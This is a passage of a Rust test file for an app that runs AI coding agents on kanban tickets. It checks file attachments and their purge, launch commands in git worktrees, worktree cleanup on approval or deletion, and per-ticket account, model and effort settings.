        .stdin_messages(&r)
        .iter()
        .map(|m| text_of(&m["message"]["content"]))
        .find(|m| m.starts_with("Ticket DEM-1 : Limiter"))
        .unwrap();
    assert!(
        first.ends_with(&format!(
            "puis termine par le bilan.\n\nFichier joint : rapport.xlsx, {}",
            file_path(&h, &t.id, &t.files[0]).display()
        )),
        "{first}"
    );
    // Its Claude Code reads the ticket's folder too.
    let argv = h
        .launches(&r)
        .into_iter()
        .rfind(|a| a.iter().any(|x| x == "stream-json"))
        .expect("the agent's process");
    assert!(
        argv.contains(&format!(
            "--add-dir={}",
            h.core.data.ticket_files(&t.id).display()
        )),
        "{argv:?}"
    );
}

#[tokio::test]
async fn a_ticket_sent_back_to_do_and_started_again_gives_its_files_to_its_new_agent() {
    let h = harness("tkf-again");
    let (p, _) = h.project(false).await;
    h.set_board(&p.id, |s| s.autopilot = false);
    let t = h
        .core
        .ticket_create(
            &p.id,
            TicketDraft {
                files: Some(vec![joined(&h, "rapport.xlsx", b"xlsx")]),
                ..draft("Relire [ok]", &["Fait"], 5)
            },
        )
        .await
        .unwrap();
    h.core.ticket_start(&t.id).unwrap();
    h.wait_ticket(&t.id, "to test", |t| t.column == Column::Review)
        .await;
    let first_agent = h.ticket(&t.id).agent_id.unwrap();
    let wt = h.worktree_of(&t.id);
    let sent_before = h.stdin_messages(&wt).len();
    // Its agent deleted, the ticket is back to do with its files as it had them.
    h.core.delete_agent(&first_agent, true).await.unwrap();
    let back = h.ticket(&t.id);
    assert_eq!((back.column, back.agent_id.clone()), (Column::Todo, None));
    assert_eq!(back.files, t.files);
    assert!(file_path(&h, &t.id, &t.files[0]).exists());
    h.core.ticket_start(&t.id).unwrap();
    h.wait_ticket(&t.id, "to test again", |t| {
        t.column == Column::Review && t.agent_id.as_deref() != Some(first_agent.as_str())
    })
    .await;
    let again = h.worktree_of(&t.id);
    let skip = if again == wt { sent_before } else { 0 };
    let sent = h.stdin_messages(&again);
    let text = text_of(&sent[skip]["message"]["content"]);
    assert!(
        text.ends_with(&format!(
            "Fichier joint : rapport.xlsx, {}",
            file_path(&h, &t.id, &t.files[0]).display()
        )),
        "{text}"
    );
}

#[tokio::test]
async fn a_file_the_purge_took_is_told_missing_to_its_agent_and_the_others_are_still_given() {
    let h = harness("tkf-purged");
    let (p, _) = h.project(false).await;
    h.set_board(&p.id, |s| s.autopilot = false);
    let t = h
        .core
        .ticket_create(
            &p.id,
            TicketDraft {
                files: Some(vec![
                    joined(&h, "recent.xlsx", b"xlsx"),
                    joined(&h, "ancien.zip", b"zip"),
                ]),
                ..draft("Relire [ok]", &["Fait"], 5)
            },
        )
        .await
        .unwrap();
    // Three days old, with two days kept: the next purge takes it, and only it.
    aged(&file_path(&h, &t.id, &t.files[1]), 3);
    h.set_settings(|s| s.attach_keep_days = 2);
    h.core.maintain_attachments();
    assert!(!file_path(&h, &t.id, &t.files[1]).exists());
    assert!(file_path(&h, &t.id, &t.files[0]).exists());
    // The ticket still lists both.
    assert_eq!(h.ticket(&t.id).files, t.files);
    h.core.ticket_start(&t.id).unwrap();
    h.wait_ticket(&t.id, "to test", |t| t.column == Column::Review)
        .await;
    let text = text_of(&h.stdin_messages(&h.worktree_of(&t.id))[0]["message"]["content"]);
    assert!(
        text.ends_with(&format!(
            "Fichier joint : recent.xlsx, {}\n\nFichier absent du dossier du ticket, non joint : ancien.zip.",
            file_path(&h, &t.id, &t.files[0]).display()
        )),
        "{text}"
    );
}

#[tokio::test]
async fn editing_a_ticket_drops_a_file_the_purge_took_from_its_list() {
    let h = harness("tkf-purged-edit");
    let (p, _) = h.project(false).await;
    h.set_board(&p.id, |s| s.autopilot = false);
    let t = h
        .core
        .ticket_create(
            &p.id,
            TicketDraft {
                files: Some(vec![
                    joined(&h, "recent.xlsx", b"xlsx"),
                    joined(&h, "ancien.zip", b"zip"),
                ]),
                ..draft("Relire", &[], 5)
            },
        )
        .await
        .unwrap();
    aged(&file_path(&h, &t.id, &t.files[1]), 3);
    h.set_settings(|s| s.attach_keep_days = 2);
    h.core.maintain_attachments();
    // Saved as the form shows it (both chips): the file that is gone is no longer the ticket's.
    let edited = h
        .core
        .ticket_update(
            &t.id,
            TicketDraft {
                files: Some(t.files.iter().map(kept_file).collect()),
                ..draft("Relire", &[], 5)
            },
        )
        .unwrap();
    assert_eq!(edited.files, [t.files[0].clone()]);
}

#[tokio::test]
async fn a_deleted_tickets_files_go_with_it_once_the_state_without_it_is_saved() {
    let h = harness("tkf-delete");
    let (p, _) = h.project(false).await;
    h.set_board(&p.id, |s| s.autopilot = false);
    let t = h
        .core
        .ticket_create(
            &p.id,
            TicketDraft {
                files: Some(vec![joined(&h, "a.zip", b"a")]),
                ..draft("Avec fichier", &[], 5)
            },
        )
        .await
        .unwrap();
    h.core.save_now();
    let state = || std::fs::read_to_string(h.core.data.state_file()).unwrap();
    assert!(state().contains(&t.id), "{}", state());
    let dir = h.core.data.ticket_dir(&t.id);
    assert!(file_path(&h, &t.id, &t.files[0]).exists());
    h.core.ticket_delete(&t.id).await.unwrap();
    // No wait for the background save: a crash now must not bring the ticket back without them.
    assert!(!state().contains(&t.id), "the saved state still has it");
    assert!(!dir.exists());
}

// ---------- launch commands in a worktree ----------

fn launch_command(id: &str, name: &str, cwd: &str) -> RunCommand {
    RunCommand {
        id: id.into(),
        name: name.into(),
        command: "npm run dev".into(),
        shell: String::new(),
        cwd: cwd.into(),
        ..Default::default()
    }
}

#[tokio::test]
async fn a_launch_command_runs_in_an_agents_worktree_with_its_folder_and_its_ports() {
    let h = harness("tk-wt-run");
    let (p, _) = h.project(true).await;
    h.core
        .update_project(Project {
            run_commands: vec![
                launch_command("c1", "Front", "web"),
                launch_command("c2", "API", "api"),
            ],
            ..h.core.project(&p.id).unwrap()
        })
        .unwrap();
    let a = h.core.create_agent(&p.id, None).await.unwrap().meta;
    // The worktree has `web`; `api` is only in the project's folder.
    std::fs::create_dir_all(Path::new(&a.cwd).join("web")).unwrap();
    std::fs::create_dir_all(Path::new(&p.path).join("api")).unwrap();
    assert_eq!(h.agent(&a.id).port_base, None);
    let spec = h.core.worktree_run(&p.id, &a.id, "c1").unwrap();
    assert_eq!(spec.name, format!("Front · {}", a.name));
    assert_eq!(spec.command, "npm run dev");
    assert_eq!(
        Path::new(&spec.cwd).canonicalize().unwrap(),
        Path::new(&a.cwd).join("web").canonicalize().unwrap()
    );
    // Its block, reserved then, is the one its test launches get.
    let base = h.agent(&a.id).port_base.expect("a block of ports");
    assert_eq!(spec.env, testlaunch::port_env(Some(base)));
    assert_eq!(
        h.core.worktree_run(&p.id, &a.id, "c1").unwrap().env,
        spec.env
    );
    // A folder its worktree lacks is refused, and the error says which and where.
    let e = h
        .core
        .worktree_run(&p.id, &a.id, "c2")
        .unwrap_err()
        .to_string();
    assert_eq!(
        e,
        format!(
            "Le dossier « api » de « API » n'existe pas dans le worktree de « {} » (sa branche ne l'a pas, ou pas encore).",
            a.name
        )
    );
    // Not an agent of this project, not a command of it.
    let other = crate::core_tests::repo(&h.dir.join("other"));
    let q = h
        .core
        .create_project(
            &other.to_string_lossy(),
            "other",
            "oklch(0.72 0.12 48)",
            true,
            None,
            true,
        )
        .await
        .unwrap();
    assert!(h.core.worktree_run(&q.id, &a.id, "c1").is_err());
    assert!(h.core.worktree_run(&p.id, &a.id, "nope").is_err());
}

#[tokio::test]
async fn a_launch_command_in_a_worktree_stops_with_its_agent_and_is_refused_once_archived() {
    let h = harness("tk-wt-run-stop");
    let (p, _) = h.project(true).await;
    h.core
        .update_project(Project {
            run_commands: vec![launch_command("c1", "Front", "")],
            ..h.core.project(&p.id).unwrap()
        })
        .unwrap();
    let a = h.core.create_agent(&p.id, None).await.unwrap().meta;
    h.core.worktree_run(&p.id, &a.id, "c1").unwrap();
    // Started as `run_start` does: kept with its test launches.
    if !test_run(&h, &a, "tk-wt-run-1") {
        return;
    }
    h.core.archive_agent(&a.id, true).await.unwrap();
    assert!(!term_running(&h, "tk-wt-run-1"));
    let e = h
        .core
        .worktree_run(&p.id, &a.id, "c1")
        .unwrap_err()
        .to_string();
    assert_eq!(
        e,
        format!(
            "« {} » est archivé : rien ne se lance dans son worktree.",
            a.name
        )
    );
    // An agent without a worktree runs nothing in one.
    h.core
        .update_project(Project {
            worktree_per_agent: false,
            ..h.core.project(&p.id).unwrap()
        })
        .unwrap();
    let plain = h.core.create_agent(&p.id, None).await.unwrap().meta;
    let e = h
        .core
        .worktree_run(&p.id, &plain.id, "c1")
        .unwrap_err()
        .to_string();
    assert_eq!(e, format!("« {} » n'a pas de worktree.", plain.name));
    assert_eq!(h.agent(&plain.id).port_base, None);
}

#[tokio::test]
async fn preparing_a_launch_gives_the_agent_the_projects_launch_commands() {
    let h = harness("tk-prepare-commands");
    let (p, _) = h.project(true).await;
    h.core
        .update_project(Project {
            run_commands: vec![
                launch_command("c1", "Front", "web"),
                launch_command("c2", "API", ""),
            ],
            ..h.core.project(&p.id).unwrap()
        })
        .unwrap();
    let a = h.core.create_agent(&p.id, None).await.unwrap().meta;
    h.core.agent_prepare_launch(&a.id).await.unwrap();
    let dir = PathBuf::from(&a.cwd);
    let listed = "\n- Front : `npm run dev` (dossier web)\n- API : `npm run dev` (dossier .)";
    h.wait("the launch commands in the request", |h| {
        h.stdin_messages(&dir).iter().any(|m| {
            let t = text_of(&m["message"]["content"]);
            t.starts_with("Prépare le lancement de test") && t.ends_with(listed)
        })
    })
    .await;
}

#[test]
fn a_ticket_agents_mode_is_one_its_own_harness_takes() {
    // ESC-52, tried for real: a ticket on OpenCode went in « Auto », which OpenCode does not
    // have, and one on Codex with a Kanban on haiku in « Demander »: the rule asked Claude Code.
    let board = BoardSettings::default();
    let on = |engine: EngineId, model: &str| {
        let defaults = crate::accounts::defaults(None, engine);
        let t = Ticket {
            model: model.into(),
            ..Default::default()
        };
        crate::tickets::ticket_agent_options(&t, &board, &defaults, &|m| {
            crate::engine::by_id(engine).supports_auto(m)
        })
        .2
    };
    assert_eq!(
        crate::accounts::defaults(None, EngineId::CLAUDE).mode,
        "auto"
    );
    assert_eq!(on(EngineId::CLAUDE, "sonnet"), "auto");
    assert_eq!(on(EngineId::CLAUDE, "haiku"), "auto");
    assert_eq!(on(EngineId::CLAUDE, "claude-haiku-4-5"), "default");
    // OpenCode has no mode « Auto »: « Demander », the closest that allows no more.
    assert_eq!(on(EngineId::OPENCODE, "sonnet"), "default");
    assert_eq!(on(EngineId::OPENCODE, ""), "default");
    // Codex and Copilot take it, whatever model of Claude Code the Kanban names.
    assert_eq!(on(EngineId::CODEX, "claude-haiku-4-5"), "auto");
    assert_eq!(on(EngineId::CODEX, "haiku"), "auto");
    assert_eq!(on(EngineId::COPILOT, "haiku"), "auto");
}

// ---------- worktrees of tickets that are over (ESC-143) ----------

#[tokio::test]
async fn validating_left_as_is_without_anything_unsaved_removes_the_worktree_and_archives_the_agent(
) {
    let h = harness("tk-keep-empty");
    let (p, r) = h.project(false).await;
    h.set_board(&p.id, |s| s.action = "keep".into());
    let (t, wt) = reviewed(&h, &p.id, "Rien [ok] [rien]").await;
    h.core.ticket_approve(&t.id).await.unwrap();
    let t = h.ticket(&t.id);
    assert_eq!(
        (t.column, t.outcome.as_deref()),
        (Column::Done, Some("◇ Laissé dans le worktree"))
    );
    assert!(h.agent(t.agent_id.as_deref().unwrap()).archived);
    assert!(!wt.exists(), "{}", wt.display());
    // Nothing on it: its branch goes too.
    assert!(!has_branch(&r, "ticket/dem-1"));
}

#[tokio::test]
async fn validating_left_as_is_with_unpushed_commits_keeps_the_worktree_and_says_why() {
    let h = harness("tk-keep-commits");
    let (p, r) = h.project(false).await;
    h.set_board(&p.id, |s| s.action = "keep".into());
    let (t, wt) = reviewed(&h, &p.id, "Commité [ok] [commite]").await;
    h.core.ticket_approve(&t.id).await.unwrap();
    let t = h.ticket(&t.id);
    assert_eq!(
        (t.column, t.outcome.as_deref()),
        (
            Column::Done,
            Some(
                "◇ Laissé dans le worktree · worktree gardé : 1 commit(s) ni mergé(s) ni poussé(s)"
            )
        )
    );
    assert_eq!(t.outcome_claude, t.outcome);
    assert!(!h.agent(t.agent_id.as_deref().unwrap()).archived);
    assert!(wt.is_dir() && has_branch(&r, "ticket/dem-1"));
}

#[tokio::test]
async fn validating_left_as_is_with_the_cleanup_off_changes_nothing() {
    let h = harness("tk-keep-off");
    let (p, r) = h.project(false).await;
    h.set_board(&p.id, |s| {
        s.action = "keep".into();
        s.cleanup = false;
    });
    let (t, wt) = reviewed(&h, &p.id, "Rien [ok] [rien]").await;
    h.core.ticket_approve(&t.id).await.unwrap();
    let t = h.ticket(&t.id);
    assert_eq!(t.outcome.as_deref(), Some("◇ Laissé dans le worktree"));
    assert!(!h.agent(t.agent_id.as_deref().unwrap()).archived);
    assert!(wt.is_dir() && has_branch(&r, "ticket/dem-1"));
}

#[tokio::test]
async fn deleting_a_ticket_under_way_with_nothing_unsaved_removes_its_worktree_after_its_teardown()
{
    let h = harness("tk-del-doing");
    let (p, r) = h.project(false).await;
    let teardown = h.dir.join("teardown.txt");
    let script = format!(
        "node -e \"require('fs').writeFileSync('{}', 'ok')\"",
        teardown.to_string_lossy().replace('\\', "/")
    );
    h.core
        .update_project(Project {
            worktree_teardown: vec![wt_step(&script, "")],
            ..p.clone()
        })
        .unwrap();
    let t = h
        .core
        .ticket_create(&p.id, draft("Long [lent]", &[], 5))
        .await
        .unwrap();
    let aid = wait_running(&h, &t.id).await;
    let wt = h.worktree_of(&t.id);
    h.core.ticket_delete(&t.id).await.unwrap();
    let a = h.agent(&aid);
    assert!(a.archived && a.worktree_kept.is_none());
    assert!(!wt.exists(), "{}", wt.display());
    // With the project's teardown first; its branch, empty, goes too.
    assert!(teardown.exists());
    assert!(!has_branch(&r, "ticket/dem-1"));
    assert!(!git(&r, &["worktree", "list"]).contains("dem-1"));
}

#[tokio::test]
async fn deleting_a_ticket_to_test_with_uncommitted_changes_keeps_its_worktree_on_its_agents_card()
{
    let h = harness("tk-del-review");
    let (p, r) = h.project(false).await;
    let (t, wt) = reviewed(&h, &p.id, "Fichier [ok]").await;
    let aid = t.agent_id.clone().unwrap();
    h.core.ticket_delete(&t.id).await.unwrap();
    let a = h.agent(&aid);
    assert!(a.archived);
    let why = "worktree gardé : 1 fichier(s) non commité(s)";
    assert_eq!(a.worktree_kept.as_deref(), Some(why));
    assert!(wt.is_dir() && has_branch(&r, "ticket/dem-1"));
    assert!(h
        .events
        .lock()
        .iter()
        .any(|e| e["type"] == "agent" && e["agent"]["worktreeKept"] == why));
    // Restored, its card says nothing of it any more.
    h.core.archive_agent(&aid, false).await.unwrap();
    assert_eq!(h.agent(&aid).worktree_kept, None);
}

#[tokio::test]
async fn deleting_a_ticket_with_the_cleanup_off_keeps_its_worktree() {
    let h = harness("tk-del-off");
    let (p, _) = h.project(false).await;
    h.set_board(&p.id, |s| s.cleanup = false);
    let t = h
        .core
        .ticket_create(&p.id, draft("Long [lent]", &[], 5))
        .await
        .unwrap();
    let aid = wait_running(&h, &t.id).await;
    let wt = h.worktree_of(&t.id);
    h.core.ticket_delete(&t.id).await.unwrap();
    let a = h.agent(&aid);
    assert!(a.archived && a.worktree_kept.is_none());
    assert!(wt.is_dir());
}

#[tokio::test]
async fn deleting_a_done_ticket_left_as_is_archives_its_agent_and_cleans_what_it_can() {
    for (title, kept) in [
        ("Rien [ok] [rien]", None),
        (
            "Fichier [ok]",
            Some("worktree gardé : 1 fichier(s) non commité(s)"),
        ),
    ] {
        let h = harness(&format!("tk-del-done-{}", kept.is_some()));
        let (p, _) = h.project(false).await;
        // Left as it is with the cleanup off: its agent and its worktree stay at the validation.
        h.set_board(&p.id, |s| {
            s.action = "keep".into();
            s.cleanup = false;
        });
        let (t, wt) = reviewed(&h, &p.id, title).await;
        let aid = t.agent_id.clone().unwrap();
        h.core.ticket_approve(&t.id).await.unwrap();
        assert!(!h.agent(&aid).archived && wt.is_dir());
        h.set_board(&p.id, |s| s.cleanup = true);
        h.core.ticket_delete(&t.id).await.unwrap();
        let a = h.agent(&aid);
        assert!(a.archived, "{title}");
        assert_eq!(a.worktree_kept.as_deref(), kept, "{title}");
        assert_eq!(wt.is_dir(), kept.is_some(), "{title}");
    }
}

#[tokio::test]
async fn deleting_a_todo_ticket_cleans_the_worktrees_of_its_earlier_agents() {
    let h = harness("tk-del-todo");
    let (p, r) = h.project(true).await;
    h.set_board(&p.id, |s| s.autopilot = false);
    let t = h
        .core
        .ticket_create(&p.id, draft("Un", &[], 5))
        .await
        .unwrap();
    // The agents it had, archived when it went back to do: one clean, one with a commit pushed
    // nowhere.
    let mut earlier = Vec::new();
    for _ in 0..2 {
        let a = h
            .core
            .create_agent_with(
                &p.id,
                AgentOptions {
                    ticket_id: Some(t.id.clone()),
                    ..Default::default()
                },
            )
            .await
            .unwrap()
            .meta;
        h.core.archive_agent(&a.id, true).await.unwrap();
        earlier.push(a);
    }
    let dirty = PathBuf::from(&earlier[1].worktree.as_ref().unwrap().path);
    std::fs::write(dirty.join("x.txt"), "x").unwrap();
    git(&dirty, &["add", "x.txt"]);
    git(&dirty, &["commit", "-qm", "x"]);
    h.core.ticket_delete(&t.id).await.unwrap();
    let clean = earlier[0].worktree.clone().unwrap();
    assert!(!Path::new(&clean.path).exists());
    assert!(!has_branch(&r, &clean.branch));
    assert!(dirty.is_dir());
    assert_eq!(
        h.agent(&earlier[1].id).worktree_kept.as_deref(),
        Some("worktree gardé : 1 commit(s) ni mergé(s) ni poussé(s)")
    );
}

#[tokio::test]
async fn validating_cleans_the_worktrees_of_the_tickets_earlier_agents() {
    let h = harness("tk-done-earlier");
    let (p, r) = h.project(true).await;
    let (t, _) = reviewed(&h, &p.id, "Fichier [ok]").await;
    // An earlier agent of the ticket, archived, with its own worktree.
    let a = h
        .core
        .create_agent_with(
            &p.id,
            AgentOptions {
                ticket_id: Some(t.id.clone()),
                ..Default::default()
            },
        )
        .await
        .unwrap()
        .meta;
    h.core.archive_agent(&a.id, true).await.unwrap();
    let old = a.worktree.clone().unwrap();
    assert!(Path::new(&old.path).is_dir());
    h.core.ticket_approve(&t.id).await.unwrap();
    assert_eq!(h.ticket(&t.id).column, Column::Done);
    assert!(!Path::new(&old.path).exists());
    assert!(!has_branch(&r, &old.branch));
}

#[tokio::test]
async fn cleaning_leftovers_removes_the_archived_agents_worktrees_but_those_holding_work() {
    let h = harness("tk-leftovers");
    let (p, r) = h.project(true).await;
    let mut made = Vec::new();
    for _ in 0..4 {
        made.push(h.core.create_agent(&p.id, None).await.unwrap().meta);
    }
    for a in &made[..3] {
        h.core.archive_agent(&a.id, true).await.unwrap();
    }
    let wt = |i: usize| made[i].worktree.clone().unwrap();
    // One with a file not committed, one with a commit pushed nowhere; the last one is not
    // archived.
    std::fs::write(Path::new(&wt(1).path).join("new.txt"), "x").unwrap();
    let committed = PathBuf::from(&wt(2).path);
    std::fs::write(committed.join("c.txt"), "c").unwrap();
    git(&committed, &["add", "c.txt"]);
    git(&committed, &["commit", "-qm", "c"]);
    // A worktree whose folder went, still registered by git.
    let gone = h.dir.join("gone-wt");
    git(
        &r,
        &[
            "worktree",
            "add",
            "-q",
            "-b",
            "gone",
            &gone.to_string_lossy(),
        ],
    );
    std::fs::remove_dir_all(&gone).unwrap();
    let report = h.core.clean_leftover_worktrees(&p.id).await.unwrap();
    assert_eq!(report.removed, 1);
    let kept: Vec<(&str, &str)> = report
        .kept
        .iter()
        .map(|k| (k.agent_id.as_str(), k.reason.as_str()))
        .collect();
    assert_eq!(kept.len(), 2, "{kept:?}");
    assert!(kept.contains(&(
        made[1].id.as_str(),
        "worktree gardé : 1 fichier(s) non commité(s)"
    )));
    assert!(kept.contains(&(
        made[2].id.as_str(),
        "worktree gardé : 1 commit(s) ni mergé(s) ni poussé(s)"
    )));
    assert!(!Path::new(&wt(0).path).exists());
    assert!(!has_branch(&r, &wt(0).branch));
    assert!(Path::new(&wt(1).path).is_dir() && committed.is_dir());
    assert!(Path::new(&wt(3).path).is_dir());
    assert!(!git(&r, &["worktree", "list"]).contains("gone-wt"));
}

#[tokio::test]
async fn an_agent_whose_worktree_was_cleaned_is_restored_from_its_branch_else_told_why() {
    let h = harness("tk-restore-cleaned");
    let (p, r) = h.project(true).await;
    let pushed = h.core.create_agent(&p.id, None).await.unwrap().meta;
    let merged = h.core.create_agent(&p.id, None).await.unwrap().meta;
    // Its work committed, and in another branch (as once pushed): its branch stays.
    let pwt = pushed.worktree.clone().unwrap();
    let pdir = PathBuf::from(&pwt.path);
    std::fs::write(pdir.join("p.txt"), "p").unwrap();
    git(&pdir, &["add", "p.txt"]);
    git(&pdir, &["commit", "-qm", "p"]);
    git(&r, &["branch", "copy-of-pushed", &pwt.branch]);
    for a in [&pushed, &merged] {
        h.core.archive_agent(&a.id, true).await.unwrap();
    }
    let report = h.core.clean_leftover_worktrees(&p.id).await.unwrap();
    assert_eq!((report.removed, report.kept.len()), (2, 0));
    assert!(!pdir.exists() && has_branch(&r, &pwt.branch));
    let mwt = merged.worktree.clone().unwrap();
    assert!(!has_branch(&r, &mwt.branch));
    h.core.archive_agent(&pushed.id, false).await.unwrap();
    assert!(pdir.join("p.txt").is_file());
    h.core.archive_agent(&merged.id, false).await.unwrap();
    assert!(!Path::new(&mwt.path).exists());
    assert!(h.items(&merged.id).iter().any(|i| i["kind"] == "notice"
        && i["text"]
            .as_str()
            .unwrap()
            .starts_with("Son worktree a été supprimé avec sa branche")));
}

// ---------- the account, the model and the effort of a ticket (ESC-153) ----------

/// `draft` whose « Compte » is `account`.
fn draft_on(title: &str, account: &str) -> TicketDraft {
    TicketDraft {
        account: Some(account.into()),
        ..draft(title, &[], 5)
    }
}

#[tokio::test]
async fn a_ticket_starts_on_the_account_it_is_set_to_and_on_auto_on_the_current_one() {
    let h = harness("tk153-start");
    let (p, _) = h.project(false).await;
    let pro = second_account(&h);
    std::fs::create_dir_all(&pro.config_dir).unwrap();
    h.set_board(&p.id, |s| s.max_parallel = 2);
    let fixed = h
        .core
        .ticket_create(&p.id, draft_on("Sur Pro [ok]", "pro"))
        .await
        .unwrap();
    let auto = h
        .core
        .ticket_create(&p.id, draft("Auto [ok]", &[], 5))
        .await
        .unwrap();
    assert_eq!((fixed.account.as_str(), auto.account.as_str()), ("pro", ""));
    // Principal is the current account: « Auto » goes there, the one set on Pro to Pro.
    assert_eq!(account_of_ticket(&h, &fixed.id).await, "pro");
    assert_eq!(account_of_ticket(&h, &auto.id).await, "principal");
    h.wait_ticket(&fixed.id, "to test", |t| t.column == Column::Review)
        .await;
    assert_eq!(
        config_dirs(&h, &h.worktree_of(&fixed.id)),
        [json!(pro.config_dir)]
    );
    // A draft that says nothing of it (the tools, the imports) leaves it as it is; an empty one
    // sets it back to « Auto ».
    h.set_board(&p.id, |s| s.autopilot = false);
    let edited = h
        .core
        .ticket_create(&p.id, draft_on("Encore [ok]", "pro"))
        .await
        .unwrap();
    let kept = h
        .core
        .ticket_update(&edited.id, draft("Encore [ok]", &[], 5))
        .unwrap();
    assert_eq!(kept.account, "pro");
    let auto = h
        .core
        .ticket_update(&edited.id, draft_on("Encore [ok]", ""))
        .unwrap();
    assert_eq!(auto.account, "");
}

#[tokio::test]
async fn a_ticket_set_on_an_account_waits_for_it_at_the_limit_rather_than_go_elsewhere() {
    let h = harness("tk153-limit");
    let (p, _) = h.project(false).await;
    // Another account would take it (Équipe), as « Auto » does: it stays.
    pro_then_team_then_principal(&h);
    h.set_settings(|s| s.handover_on_limit = true);
    let t = h
        .core
        .ticket_create(&p.id, draft_on("Un [ok]", "pro"))
        .await
        .unwrap();
    h.wait_resume_planned(&t.id).await;
    let agent = h.ticket(&t.id).agent_id.unwrap();
    h.core.turn_ended(&agent, TurnEnd::Limited).await;
    let a = h.agent(&agent);
    assert_eq!((a.account.as_str(), a.moved_from.as_deref()), ("pro", None));
    assert!(a.resume_at.is_some());
    assert_eq!(h.ticket(&t.id).column, Column::Doing);
    assert_eq!(h.ticket(&t.id).blocked, None);
    assert_eq!(config_dirs(&h, &h.worktree_of(&t.id)).len(), 1);
}

#[tokio::test]
async fn a_ticket_set_on_an_account_held_by_its_quota_waits_while_the_others_start() {
    let h = harness("tk153-held");
    let (p, _) = h.project(false).await;
    let pro = second_account(&h);
    std::fs::create_dir_all(&pro.config_dir).unwrap();
    h.set_board(&p.id, |s| s.max_parallel = 2);
    used_for_an_hour(&h, "pro", 100.0).await;
    let fixed = h
        .core
        .ticket_create(&p.id, draft_on("Sur Pro [ok]", "pro"))
        .await
        .unwrap();
    let auto = h
        .core
        .ticket_create(&p.id, draft("Auto [ok]", &[], 5))
        .await
        .unwrap();
    assert_eq!(account_of_ticket(&h, &auto.id).await, "principal");
    h.wait_board_idle().await;
    assert_eq!(h.ticket(&fixed.id).column, Column::Todo);
    // Pro free again: it starts there.
    used_for_an_hour(&h, "pro", 10.0).await;
    h.core.pause_tick();
    h.core.schedule();
    assert_eq!(account_of_ticket(&h, &fixed.id).await, "pro");
}

#[tokio::test]
async fn a_ticket_whose_account_is_removed_goes_back_to_auto_and_says_so() {
    let h = harness("tk153-removed");
    let (p, _) = h.project(false).await;
    second_account(&h);
    h.set_board(&p.id, |s| s.autopilot = false);
    let t = h
        .core
        .ticket_create(&p.id, draft_on("Sur Pro [ok]", "pro"))
        .await
        .unwrap();
    h.set_settings(|s| s.accounts.retain(|a| a.id != "pro"));
    let back = h.ticket(&t.id);
    assert_eq!(back.account, "");
    assert_eq!(
        back.account_lost.as_deref(),
        Some("Le compte Pro n’existe plus : repassé en « Auto ».")
    );
    assert!(
        h.alerts()
            .iter()
            .any(|a| a.ends_with("DEM-1 : le compte Pro n’existe plus, repassé en « Auto »")),
        "{:?}",
        h.alerts()
    );
    // It is not stuck: it starts, on the current account.
    h.core.ticket_start(&t.id).unwrap();
    assert_eq!(account_of_ticket(&h, &t.id).await, "principal");
    // Saved again from its form, what its card said goes.
    let other = h
        .core
        .ticket_create(&p.id, draft("Deux [ok]", &[], 5))
        .await
        .unwrap();
    h.core
        .edit_ticket(&other.id, |t| {
            t.account_lost = Some("…".into());
            Ok(())
        })
        .unwrap();
    let saved = h
        .core
        .ticket_update(&other.id, draft("Deux [ok]", &[], 5))
        .unwrap();
    assert_eq!(saved.account_lost, None);
}

#[tokio::test]
async fn a_ticket_whose_account_is_signed_out_starts_on_auto_and_says_so() {
    let h = harness("tk153-signed-out");
    let (p, _) = h.project(false).await;
    second_account(&h);
    h.record_usage("pro", Reading::NotSignedIn).await;
    let t = h
        .core
        .ticket_create(&p.id, draft_on("Sur Pro [ok]", "pro"))
        .await
        .unwrap();
    assert_eq!(account_of_ticket(&h, &t.id).await, "principal");
    let t = h.ticket(&t.id);
    assert_eq!(t.account, "");
    assert_eq!(
        t.account_lost.as_deref(),
        Some("Le compte Pro n’est pas connecté : repassé en « Auto ».")
    );
}

#[tokio::test]
async fn a_ticket_is_refused_an_account_its_project_may_not_use() {
    let h = harness("tk153-refused");
    let (p, _) = h.project(false).await;
    let q = h.second_project().await;
    second_account(&h);
    // Pro is reserved to the other project.
    h.set_settings(|s| {
        for a in s.accounts.iter_mut().filter(|a| a.id == "pro") {
            a.projects = vec![q.id.clone()];
        }
    });
    let e = h
        .core
        .ticket_create(&p.id, draft_on("Sur Pro [ok]", "pro"))
        .await
        .unwrap_err()
        .to_string();
    assert_eq!(e, "Le compte « Pro » est réservé à d’autres projets.");
    let unknown = h
        .core
        .ticket_create(&p.id, draft_on("Sur rien [ok]", "nope"))
        .await
        .unwrap_err()
        .to_string();
    assert_eq!(unknown, "compte « nope » introuvable");
    // Its own project takes it; an edit here does not.
    h.set_board(&q.id, |s| s.autopilot = false);
    h.set_board(&p.id, |s| s.autopilot = false);
    let ok = h
        .core
        .ticket_create(&q.id, draft_on("Sur Pro [ok]", "pro"))
        .await
        .unwrap();
    assert_eq!(ok.account, "pro");
    let mine = h
        .core
        .ticket_create(&p.id, draft("Auto [ok]", &[], 5))
        .await
        .unwrap();
    let e = h
        .core
        .ticket_update(&mine.id, draft_on("Auto [ok]", "pro"))
        .unwrap_err()
        .to_string();
    assert_eq!(e, "Le compte « Pro » est réservé à d’autres projets.");
    // A private project with an account of its own does not take a shared one.
    let team = extra_account(&h, "equipe", "Équipe");
    let mut project = h.core.project(&p.id).unwrap();
    project.private = true;
    h.core.update_project(project).unwrap();
    // Its harness turned on for it by the user (ESC-404).
    crate::harness_scope_tests::turn_on_every_harness(&h, &p.id);
    h.set_settings(|s| {
        for a in s.accounts.iter_mut().filter(|a| a.id == team.id) {
            a.projects = vec![p.id.clone()];
        }
    });
    let e = h
        .core
        .ticket_update(&mine.id, draft_on("Auto [ok]", "principal"))
        .unwrap_err()
        .to_string();
    assert_eq!(
        e,
        "Le projet privé « demo » n’utilise que ses propres comptes : « Principal » est partagé avec d’autres projets."
    );
    let set = h
        .core
        .ticket_update(&mine.id, draft_on("Auto [ok]", "equipe"))
        .unwrap();
    assert_eq!(set.account, "equipe");
}

#[tokio::test]
async fn a_ticket_agent_goes_with_the_model_and_the_effort_of_its_form_over_the_boards() {
    let h = harness("tk153-model");
    let (p, _) = h.project(false).await;
    h.set_board(&p.id, |s| {
        s.model = "sonnet".into();
        s.effort = "low".into();
    });
    let t = h
        .core
        .ticket_create(
            &p.id,
            TicketDraft {
                model: Some("opus".into()),
                effort: Some("max".into()),
                ..draft("Architecture [ok]", &[], 5)
            },
        )
        .await
        .unwrap();
    assert_eq!((t.model.as_str(), t.effort.as_str()), ("opus", "max"));
    h.wait_ticket(&t.id, "to test", |t| t.column == Column::Review)
        .await;
    let a = h.agent_of(&t.id);
    assert_eq!((a.model.as_str(), a.effort.as_str()), ("opus", "max"));
